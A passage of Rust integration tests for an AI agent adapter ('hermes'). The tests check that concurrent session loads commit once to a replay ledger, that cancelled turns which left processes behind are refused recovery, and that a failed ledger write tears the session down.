                .map(|bytes| bytes.is_empty())
                .unwrap_or(true),
            "the old stubborn child was actually signalled during cleanup"
        );
        assert_eq!(
            home_owner_generation(&home),
            Some(new_generation),
            "the new generation still owns the home"
        );
        // The new generation's turn proceeds normally and its own shutdown
        // cleans the whole home.
        let handle = new_turn.turn_handle().clone();
        assert!(new.interrupt(&new_session, &handle).await.unwrap());
        collect_rest(&mut new_turn).await.unwrap();
        assert!(matches!(
            new_turn.terminal(),
            Some(TurnStatus::Interrupted { reason }) if reason == "user"
        ));
        new.shutdown().await;
        assert!(
            wait_home_empty(&home, Duration::from_secs(10)).await,
            "the owner's shutdown cleans the home"
        );
        drop(new_turn);
        drop(new);
        assert_eq!(home_owner_generation(&home), None, "ownership is released");
    }
}

// ---- round 3 review: load ledger compare-and-set (B4) ------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_concurrent_loads_commit_once_and_never_pollute_the_baseline() {
    // (a) Two concurrent loads of the same verified replay are idempotent.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [{"behavior": "text"}], "load": {"replay": text_replay("hello-world", "hello-world")}}),
        false,
    );
    let adapter = launch(&fixture, "concurrent-load", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hello-world"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let (first, second) = tokio::join!(
        adapter.adopt_session(adopt_request(&fixture, &session_id, None)),
        adapter.adopt_session(adopt_request(&fixture, &session_id, None)),
    );
    first.unwrap();
    second.unwrap();
    assert_eq!(adapter.replay_ledger_summary().await.loads, 2);
    adapter.shutdown().await;

    // (b) Concurrent loads whose replays differ without a turn in between:
    // the per-adapter load gate serialises them and the compare-and-set
    // commit lets only the first one write. The other fails closed and the
    // verified baseline stays the first replay's fingerprint (the original
    // replay still verifies as `Same`, the deviant one still fails).
    let replay_a = text_replay("hello-world", "hello-world");
    let mut replay_b = replay_a.clone();
    replay_b
        .as_array_mut()
        .unwrap()
        .push(text_replay("second", "second")[0].clone());
    let fixture = make_fixture(
        &json!({
            "prompt_scripts": [{"behavior": "text"}],
            "load": {"replay_sequence": [replay_a, replay_b, replay_a]}
        }),
        false,
    );
    let adapter = launch(&fixture, "concurrent-load", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hello-world"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let (first, second) = tokio::join!(
        adapter.adopt_session(adopt_request(&fixture, &session_id, None)),
        adapter.adopt_session(adopt_request(&fixture, &session_id, None)),
    );
    let error = match (first, second) {
        (Ok(_), Ok(_)) => panic!("a changed replay without a turn must fail closed"),
        (Err(error), Ok(_)) | (Ok(_), Err(error)) => error,
        (Err(a), Err(b)) => panic!("the first load must verify: {a:?} / {b:?}"),
    };
    assert!(
        error.to_string().contains("history_inconsistent_load"),
        "{error}"
    );
    assert_eq!(adapter.replay_ledger_summary().await.loads, 1);
    adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("the verified baseline must survive: {error}"));
    assert_eq!(adapter.replay_ledger_summary().await.loads, 2);
    adapter.shutdown().await;

    // (c) A concurrent load that fails model validation after its replay was
    // verified commits nothing: only the verified load is counted and the
    // verified baseline still answers `Same` afterwards.
    let catalog = json!({"availableModels": [{"modelId": "custom:fake-model", "name": "Fake Model"}], "currentModelId": "custom:fake-model"});
    let fixture = make_fixture(
        &json!({
            "prompt_scripts": [{"behavior": "text"}],
            "load": {
                "replay": replay_a,
                "models_sequence": [catalog, {"availableModels": [], "currentModelId": null}, catalog]
            }
        }),
        false,
    );
    let adapter = launch(&fixture, "concurrent-load", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hello-world"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let (first, second) = tokio::join!(
        adapter.adopt_session(adopt_request(&fixture, &session_id, None)),
        adapter.adopt_session(adopt_request(&fixture, &session_id, None)),
    );
    let error = match (first, second) {
        (Err(error), Ok(_)) | (Ok(_), Err(error)) => error,
        (first, second) => panic!("exactly one load must fail: {first:?} / {second:?}"),
    };
    assert!(
        matches!(error, AdapterError::ModelUnavailable { .. }),
        "{error}"
    );
    assert_eq!(adapter.replay_ledger_summary().await.loads, 1);
    adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| {
            panic!("the verified baseline must survive the failed load: {error}")
        });
    assert_eq!(adapter.replay_ledger_summary().await.loads, 2);
    adapter.shutdown().await;
}

// ---- round 3 review: cancelled-turn projection claim (B5) -------------------------------

fn ledger_path(fixture: &Fixture) -> PathBuf {
    find_hermes_home(&fixture.root)
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .join(REPLAY_LEDGER_FILE)
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_residual_cancelled_turn_is_refused_before_recovery() {
    // B5: a cancelled turn whose bounded cleanup left processes behind is
    // never recovered, however its record is reached: recovery is refused
    // before any projection and the ledger is left untouched.
    let fixture = make_fixture(
        &json!({
            "prompt_scripts": [
                {"behavior": "tool_wait_cancel", "tool": {"id": "native-tool-cancel", "spawn": "sleep 120", "kill_on_cancel": true}},
                {"behavior": "text"}
            ],
            "load": {"replay_from_cancelled_turn": true, "replay_variant": "ok"}
        }),
        false,
    );
    let adapter = launch(&fixture, "residual-recover", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(
            &session_id,
            turn_request(&fixture, "run the sleep tool then stop"),
        )
        .await
        .unwrap();
    collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::ToolInputStarted { .. }),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let handle = turn.turn_handle().clone();
    assert!(adapter.interrupt(&session_id, &handle).await.unwrap());
    collect_rest(&mut turn).await.unwrap();
    adapter.shutdown().await;
    // The persisted record reads as residual and unprojected (the state a
    // crash between the residual mark and the projection would leave).
    let path = ledger_path(&fixture);
    let mut ledger: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    for record in ledger["cancelled"].as_array_mut().unwrap() {
        record["residual"] = json!(true);
        record["projected"] = json!(false);
    }
    std::fs::write(&path, serde_json::to_vec(&ledger).unwrap()).unwrap();
    write_scenario(
        &fixture,
        &json!({
            "prompt_scripts": [{"behavior": "text"}],
            "list_sessions": [{"sessionId": session_id, "cwd": fixture.workspace.to_string_lossy().into_owned()}],
            "load": {"replay": cancelled_replay("ok", "run the sleep tool then stop")}
        }),
    );
    let adapter = launch(&fixture, "residual-recover", launch_options(None, None))
        .await
        .unwrap();
    adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    let error = adapter
        .recover_turn(&session_id, &handle)
        .await
        .expect_err("a residual turn is not recoverable");
    assert!(matches!(error, AdapterError::Unsupported(_)), "{error}");
    assert!(error.to_string().contains("process_residual"), "{error}");
    assert_eq!(adapter.last_diagnostic().await, Some("process_residual"));
    let text = std::fs::read_to_string(&path).unwrap();
    assert!(text.contains("\"residual\":true"));
    assert!(!text.contains("\"projected\":true"), "nothing was claimed");
    assert!(
        !read_log(&fixture.log_path)
            .iter()
            .any(|entry| entry.get("method") == Some(&json!("session/prompt"))),
        "recovery never re-sends the prompt"
    );
    adapter.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_ledger_write_failure_on_cancel_fails_closed_and_tears_down() {
    // B5: when the cancelled turn's record cannot be persisted, nothing is
    // projected, the turn ends `Incomplete(ledger_unavailable)` and the whole
    // session tree is torn down: the agent and the tool child the agent left
    // running do not survive an unverifiable turn.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [
            {"behavior": "tool_wait_cancel", "tool": {"id": "native-tool-cancel", "spawn": "sleep 120", "kill_on_cancel": false}},
            {"behavior": "text"}
        ]}),
        false,
    );
    let adapter = launch(&fixture, "ledger-failure", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "run the sleep tool"))
        .await
        .unwrap();
    collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::ToolInputStarted { .. }),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let child_pids: Vec<u32> = wait_for_file(&fixture.pids_path, Duration::from_secs(5))
        .await
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|pid| pid.as_u64())
        .map(|pid| pid as u32)
        .collect();
    assert_eq!(child_pids.len(), 1);
    // Make the ledger unwritable: the session root rejects new files.
    let path = ledger_path(&fixture);
    let session_root = path.parent().unwrap();
    use std::os::unix::fs::PermissionsExt as _;
    let original_mode = std::fs::metadata(session_root)
        .unwrap()
        .permissions()
        .mode();
    std::fs::set_permissions(session_root, std::fs::Permissions::from_mode(0o500)).unwrap();
    let handle = turn.turn_handle().clone();
    assert!(adapter.interrupt(&session_id, &handle).await.unwrap());
    let rest = collect_rest(&mut turn).await;
    std::fs::set_permissions(session_root, std::fs::Permissions::from_mode(original_mode)).unwrap();
    let rest = rest.unwrap_or_else(|error| panic!("{error}"));
    // The agent's own `tool_call_update(failed)` is still projected; the
    // cancel projection (`Aborted`) is what must not happen without the
    // persisted record.
    assert!(
        !rest.iter().any(|event| matches!(
            event,
            AdapterEvent::ToolFailed { error, .. }
                if error.category == clowder_daemon::opencode::SafeErrorCategory::Aborted
        )),
        "nothing is projected without the persisted record: {rest:?}"
    );
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolFailed { .. })),
        "the upstream tool update is still projected: {rest:?}"
    );
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Incomplete { reason }) if reason == "ledger_unavailable"
    ));
    assert_eq!(adapter.last_diagnostic().await, Some("ledger_unavailable"));
    let persisted = std::fs::read_to_string(&path)
        .ok()
        .and_then(|text| serde_json::from_str::<Value>(&text).ok());
    assert!(
        persisted
            .as_ref()
            .and_then(|ledger| ledger["cancelled"].as_array())
            .is_none_or(|records| records.is_empty()),
        "no record may exist"
    );
    // The teardown killed the agent and the child it left behind.
    let home = find_hermes_home(&fixture.root);
    assert!(
        wait_home_empty(&home, Duration::from_secs(10)).await,
        "an unverifiable turn never leaves processes behind"
    );
    assert!(child_pids.iter().all(|pid| !pid_alive(*pid)));
    adapter.shutdown().await;
}
